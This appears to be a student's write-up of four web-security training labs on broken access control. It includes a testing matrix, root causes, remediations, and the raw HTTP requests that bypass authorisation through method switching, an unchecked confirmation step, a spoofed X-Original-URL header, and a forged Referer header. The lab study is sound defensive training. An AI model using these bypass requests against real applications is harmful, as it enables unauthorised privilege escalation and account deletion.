# Week 1 — Broken Access Control Testing Matrix & Evidence

## Authorization Testing Matrix

| Lab | Endpoint | HTTP Method | Role Tested | Expected Status | Actual Status | Flaw Type |
|---|---|---|---|---|---|---|
| Lab 1 | `/admin-roles` | `POST` | `wiener` (Standard User) | `401` / `403` | `401 Unauthorized` | Access Control Enforced (Baseline) |
| Lab 1 | `/admin-roles?username=wiener&action=upgrade` | `GET` | `wiener` (Standard User) | `401` / `403` | `302 Found` (Upgraded to Admin) | Broken Function-Level Authorization (BFLA) — Method-Based Bypass |
| Lab 2 | `/admin-roles` (Step 1) | `POST` | `wiener` (Standard User) | `401` / `403` | `401 Unauthorized` | Access Control Enforced (Baseline) |
| Lab 2 | `/admin-roles` (Step 2, `confirmed=true`) | `POST` | `wiener` (Standard User) | `401` / `403` | `302 Found` (Upgraded to Admin) | Broken Function-Level Authorization (BFLA) — Missing Step-2 Access Control |
| Lab 3 | `/admin` | `GET` | Unauthenticated | `403 Forbidden` | `403 Forbidden` | Front-End Proxy Restriction (Baseline) |
| Lab 3 | `/?username=carlos` (`X-Original-URL: /admin/delete`) | `GET` | Unauthenticated | `403 Forbidden` | `302 Found` (User Deleted) | Reverse-Proxy URL-Based Access Control Bypass |
| Lab 4 | `/admin-roles?username=wiener&action=upgrade` (`Referer: /admin`) | `GET` | `wiener` (Standard User) | `401` / `403` | `302 Found` (Upgraded to Admin) | Broken Function-Level Authorization (BFLA) — Referer-Based Access Control |

---

## Lab 1: Method-Based Access Control Bypass

- **Root Cause:** The application enforced administrator role checks only on `POST /admin-roles`, while the route handler also processed `GET` requests with query parameters without validating the caller's role.
- **Remediation:** Enforce role-based authorization centrally in middleware/controllers independent of HTTP method, and restrict state-changing administrative endpoints strictly to `POST` (returning `405 Method Not Allowed` for all other verbs).

### Blocked Request & Response (Baseline)
```http
POST /admin-roles HTTP/1.1
Host: 0a57001d0465f2e687fa436e00b700a2.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Cookie: session=<REDACTED_WIENER_SESSION>

username=wiener&action=upgrade
```

```http
HTTP/1.1 401 Unauthorized
Content-Type: application/json; charset=utf-8
Content-Length: 14

"Unauthorized"
```

### Bypass Request & Response (Exploit)
```http
GET /admin-roles?username=wiener&action=upgrade HTTP/1.1
Host: 0a57001d0465f2e687fa436e00b700a2.web-security-academy.net
Cookie: session=<REDACTED_WIENER_SESSION>
```

```http
HTTP/1.1 302 Found
Location: /admin
Content-Length: 0
```

---

## Lab 2: Multi-Step Access Control Bypass

- **Root Cause:** The application verified administrator privileges on Step 1 of the role-upgrade workflow, but omitted authorization checks on the Step 2 confirmation endpoint (`confirmed=true`), assuming only users who passed Step 1 could reach it.
- **Remediation:** Enforce server-side session and role validation independently on every step of multi-step workflows, and bind confirmation state to a server-side token tied to the authenticated admin session.

### Bypass Request & Response (Exploit)
```http
POST /admin-roles HTTP/1.1
Host: 0a960090048eaa8882b5bb9e002200b0.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Cookie: session=<REDACTED_WIENER_SESSION>

action=upgrade&confirmed=true&username=wiener
```

```http
HTTP/1.1 302 Found
Location: /admin
Content-Length: 0
```

---

## Lab 3: URL-Based Reverse-Proxy Access Control Bypass

- **Root Cause:** Access to `/admin` was enforced only at the front-end reverse proxy based on the request line, while the back-end framework honored the client-controlled `X-Original-URL` header to override routing—allowing unauthenticated requests to reach `/admin/delete`.
- **Remediation:** Strip untrusted routing headers (`X-Original-URL`, `X-Rewrite-URL`) at the reverse proxy, disable override-header handling in the backend framework, and enforce authentication and authorization directly at the application layer.

### Bypass Request (Exploit)
```http
GET /?username=carlos HTTP/1.1
Host: <LAB_HOST>.web-security-academy.net
X-Original-URL: /admin/delete
```

---

## Lab 4: Referer-Based Access Control Bypass

- **Root Cause:** The `/admin-roles` endpoint relied on the client-controlled `Referer` header ending in `/admin` to determine whether the request originated from an administrator, rather than validating the caller's role from the server-side session.
- **Remediation:** Never use `Referer` or other client-supplied headers for authorization decisions; validate the caller's `admin` role strictly against the server-side session store and reject `GET` requests for state-changing actions.

### Bypass Request & Response (Exploit)
```http
GET /admin-roles?username=wiener&action=upgrade HTTP/1.1
Host: 0ac5005103881afc807a9f53009b007a.web-security-academy.net
Referer: [https://0ac5005103881afc807a9f53009b007a.web-security-academy.net/admin](https://0ac5005103881afc807a9f53009b007a.web-security-academy.net/admin)
Cookie: session=<REDACTED_WIENER_SESSION>
```

```http
HTTP/1.1 302 Found
Location: /admin
Content-Length: 0
```